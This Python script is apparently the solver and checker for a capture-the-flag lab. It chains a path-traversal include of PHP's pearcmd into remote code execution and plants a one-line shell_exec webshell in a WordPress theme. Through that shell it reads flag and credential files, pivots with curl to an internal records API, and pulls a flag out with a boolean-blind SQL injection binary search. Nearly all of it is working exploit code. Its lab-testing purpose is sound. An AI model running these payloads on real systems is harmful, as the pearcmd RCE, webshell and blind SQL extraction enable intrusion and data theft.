#!/usr/bin/env python3
import argparse
import base64
import hashlib
import http.client as hc
import ipaddress
import json
import re
import secrets
import socket
import time
import urllib.parse

HEX64 = re.compile(r"\b[0-9a-f]{64}\b")
RESULTS = []
FLAGS = {}


def step(name, ok, detail=""):
    RESULTS.append((name, bool(ok)))
    detail = re.sub(HEX64, "<64hex>", str(detail or ""))[:180]
    print(f"[{'PASS' if ok else 'FAIL'}] {name}" + (f" - {detail}" if detail else ""), flush=True)
    return bool(ok)


def require(name, ok, detail=""):
    if not step(name, ok, detail):
        raise RuntimeError(name)


def http(host, port, method, path, body=None, headers=None, timeout=30):
    conn = hc.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        response = conn.getresponse()
        data = response.read()
        return response.status, data.decode(errors="replace")
    finally:
        conn.close()


def tcp_open(host, port, timeout=3):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def traversal():
    return "templates%252f" + "%252e%252e%252f" * 7 + "usr%252flocal%252flib%252fphp%252fpearcmd"


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("edge_ip")
    parser.add_argument("--agent-token")
    args = parser.parse_args()
    edge = str(ipaddress.IPv4Address(args.edge_ip))
    if edge.split(".")[-1] != "10":
        raise SystemExit("edge_ip must be the team /24 .10 address")
    base = ".".join(edge.split(".")[:3])
    portal = base + ".20"
    wpdb = base + ".21"
    records = base + ".30"
    backup = base + ".40"
    shell_name = f"wt-{secrets.token_hex(8)}.php"

    def shell(command, timeout=60):
        path = f"/wp-content/themes/twentyfourteen/page-templates/{shell_name}?c={urllib.parse.quote(command)}"
        status, text = http(edge, 8080, "GET", path, timeout=timeout)
        if status != 200:
            raise RuntimeError(f"webshell HTTP {status}")
        return text

    try:
        for label, host, port in (
            ("portal:8080", portal, 8080),
            ("wpdb:3306", wpdb, 3306),
            ("records:8084", records, 8084),
            ("backup:3306", backup, 3306),
        ):
            require(f"entry cannot directly connect to {label}", not tcp_open(host, port))

        status, body = http(edge, 8080, "GET", "/")
        require("edge gateway reachable", status == 200 and "Legacy Records Portal" in body, f"HTTP {status}")

        path = f"/?page_id=2&pagename={traversal()}&+config-show"
        status, body = http(edge, 8080, "GET", path)
        require(
            "CVE-2026-87902 includes pearcmd with argv",
            status == 200 and "CONFIGURATION (CHANNEL PEAR.PHP.NET)" in body,
            f"HTTP {status}",
        )

        payload = "<?=shell_exec($_GET[chr(99)])?>"
        target = f"/var/www/html/wp-content/themes/twentyfourteen/page-templates/{shell_name}"
        create = f"/?page_id=2&pagename={traversal()}&+config-create+/{payload}+{target}"
        status, body = http(edge, 8080, "GET", create, timeout=60)
        require(
            "pearcmd config-create writes web-accessible PHP",
            status == 200 and "Successfully created default configuration file" in body,
            f"HTTP {status}",
        )
        time.sleep(1)
        identity = shell("id")
        require("WordPress RCE executes id as www-data", "uid=33" in identity, identity)

        portal_flag = shell("cat /opt/sysfield/portal-flag")
        match = HEX64.search(portal_flag)
        require("portal-flag read through RCE", bool(match))
        FLAGS["portal-flag"] = match.group(0)

        credential = shell("cat /opt/legacy/credential.txt").strip()
        require("records credential read through RCE", "legacy-internal-token-7f3a9c2e" in credential)
        client_config = shell("cat /opt/legacy/records-client.conf")
        require(
            "portal discloses records client endpoint after RCE",
            f"RECORDS_URL=http://{records}:8084" in client_config
            and "RECORDS_TOKEN_FILE=/opt/legacy/credential.txt" in client_config,
            client_config,
        )

        records_home = shell(f"curl -sS --max-time 20 http://{records}:8084/")
        require(
            "records home provides archive search form",
            '<form action="/api/search" method="GET">' in records_home
            and '<input name="q" value="archive">' in records_home,
            records_home,
        )

        def records_url(query):
            return f"http://{records}:8084/api/search?{urllib.parse.urlencode({'q': query})}"

        auth = "-H 'Authorization: Bearer legacy-internal-token-7f3a9c2e'"
        denied = shell(f"curl -sS --max-time 20 -o /dev/null -w '%{{http_code}}' '{records_url('archive')}'")
        require("records search rejects missing Bearer credential", re.search(r"\b401\b", denied) is not None, denied)
        normal = shell(f"curl -sS --max-time 20 {auth} '{records_url('archive')}'")
        require(
            "records search exposes backup breadcrumb but no formal flag",
            "db-sync.php" in normal and "restore_key" in normal and not HEX64.search(normal),
            normal,
        )
        broken = shell(f"curl -sS --max-time 20 {auth} -o /dev/null -w '%{{http_code}}' '{records_url(chr(39))}'")
        require("records search safely hides malformed SQL details", re.search(r"\b400\b", broken) is not None, broken)
        union = shell(
            f"curl -sS --max-time 20 {auth} '{records_url(chr(39) + ' UNION SELECT 1,name,value FROM private_flags-- -')}'"
        )
        comment_union = "x'/**/UNION/**/SELECT/**/1,name,value/**/FROM/**/private_flags-- -"
        union_comments = shell(
            f"curl -sS --max-time 20 {auth} '{records_url(comment_union)}'"
        )
        require(
            "records rejects UNION extraction and comment-separated bypass",
            '"error":"invalid search"' in union and '"error":"invalid search"' in union_comments
            and not HEX64.search(union) and not HEX64.search(union_comments),
            union + union_comments,
        )

        def blind_probe(query):
            body = shell(f"curl -sS --max-time 20 {auth} '{records_url(query)}'")
            if '"error"' in body:
                raise RuntimeError("blind probe rejected")
            return "Offline archive" in body

        require(
            "records boolean-blind oracle distinguishes true and false",
            blind_probe("' AND 1=1-- -") and not blind_probe("' AND 1=2-- -"),
        )
        require(
            "records blind schema oracle confirms private_flags",
            blind_probe("' AND (SELECT COUNT(*) FROM sqlite_master WHERE name='private_flags')=1-- -")
            and not blind_probe("' AND (SELECT COUNT(*) FROM sqlite_master WHERE name='definitely_missing')=1-- -"),
        )
        alphabet = "0123456789abcdef"
        characters = []
        for position in range(1, 65):
            low, high = 0, len(alphabet) - 1
            while low < high:
                mid = (low + high + 1) // 2
                candidate = alphabet[mid]
                query = (
                    f"' AND (SELECT substr(value,{position},1) FROM private_flags "
                    f"WHERE name='records-flag')>='{candidate}'-- -"
                )
                if blind_probe(query):
                    low = mid
                else:
                    high = mid - 1
            characters.append(alphabet[low])
        records_flag = "".join(characters)
        require("records-flag extracted through 64-position boolean-blind extraction", HEX64.fullmatch(records_flag) is not None)
        FLAGS["records-flag"] = records_flag
        retired = shell(
            f"curl -sS --max-time 20 {auth} -o /dev/null -w '%{{http_code}}' http://{records}:8084/api/internal/canary"
        )
        require("old direct canary endpoint no longer exposes records-flag", re.search(r"\b404\b", retired) is not None, retired)

        decoy = shell("php /opt/legacy/db-sync.php", timeout=90)
        require("backup decoy client reaches MySQL", "coredb-full" in decoy and "restore_key" in decoy, decoy[:400])
        require("backup locks decoy without restore key", '"status":"locked"' in decoy and not HEX64.search(decoy))

        probe_code = f'''<?php
$m = new mysqli("{backup}", "archive_reader", "Archive#Read2026", "backup");
$checks = ["flag_denied" => false];
try {{
    $result = $m->query("SELECT value FROM flag");
    $checks["flag_denied"] = $result === false;
}} catch (Throwable $e) {{
    $checks["flag_denied"] = true;
}}
$checks["grants"] = [];
$result = $m->query("SHOW GRANTS");
foreach ($result as $row) {{
    $checks["grants"][] = current($row);
}}
echo json_encode($checks);
'''
        encoded_probe = base64.b64encode(probe_code.encode()).decode()
        denied_reader = shell(f"printf %s {encoded_probe} | base64 -d | php", timeout=60)
        require(
            "backup reader cannot select flag and has no FILE privilege",
            '"flag_denied":true' in denied_reader and "ALL PRIVILEGES" not in denied_reader
            and re.search(r"\bFILE\b", denied_reader) is None,
            denied_reader,
        )

        arbitrary_key = secrets.token_hex(32)
        arbitrary_result = shell(f"php /opt/legacy/db-sync.php --restore {arbitrary_key}", timeout=90)
        require("arbitrary 64-hex restore key unlocks backup decoy", bool(HEX64.search(arbitrary_result)), arbitrary_result[:400])

        if args.agent_token:
            token_digest = hashlib.sha256(args.agent_token.encode()).hexdigest()
            restore_key = hashlib.sha256(f"backup-restore-v1:{portal}:{token_digest}".encode()).hexdigest()
            restored = shell(f"php /opt/legacy/db-sync.php --restore {restore_key}", timeout=90)
            fake = HEX64.search(restored)
            require("computed nested-hash restore key unlocks backup decoy", bool(fake), restored[:400])
            require("backup contains a distinct fake flag", bool(fake and fake.group(0) not in FLAGS.values()))
            require("restore flow does not print credential material", args.agent_token not in restored and token_digest not in restored)

        require("two distinct formal flags", len(set(FLAGS.values())) == 2)
    except Exception as exc:
        step("walkthrough execution", False, exc)

    print("FLAGS_JSON " + json.dumps(FLAGS, sort_keys=True), flush=True)
    failures = [name for name, ok in RESULTS if not ok]
    print(f"SUMMARY total={len(RESULTS)} pass={len(RESULTS)-len(failures)} fail={len(failures)}", flush=True)
    for name in failures:
        print(f"FAILED {name}", flush=True)
    return 1 if failures else 0


if __name__ == "__main__":
    raise SystemExit(main())
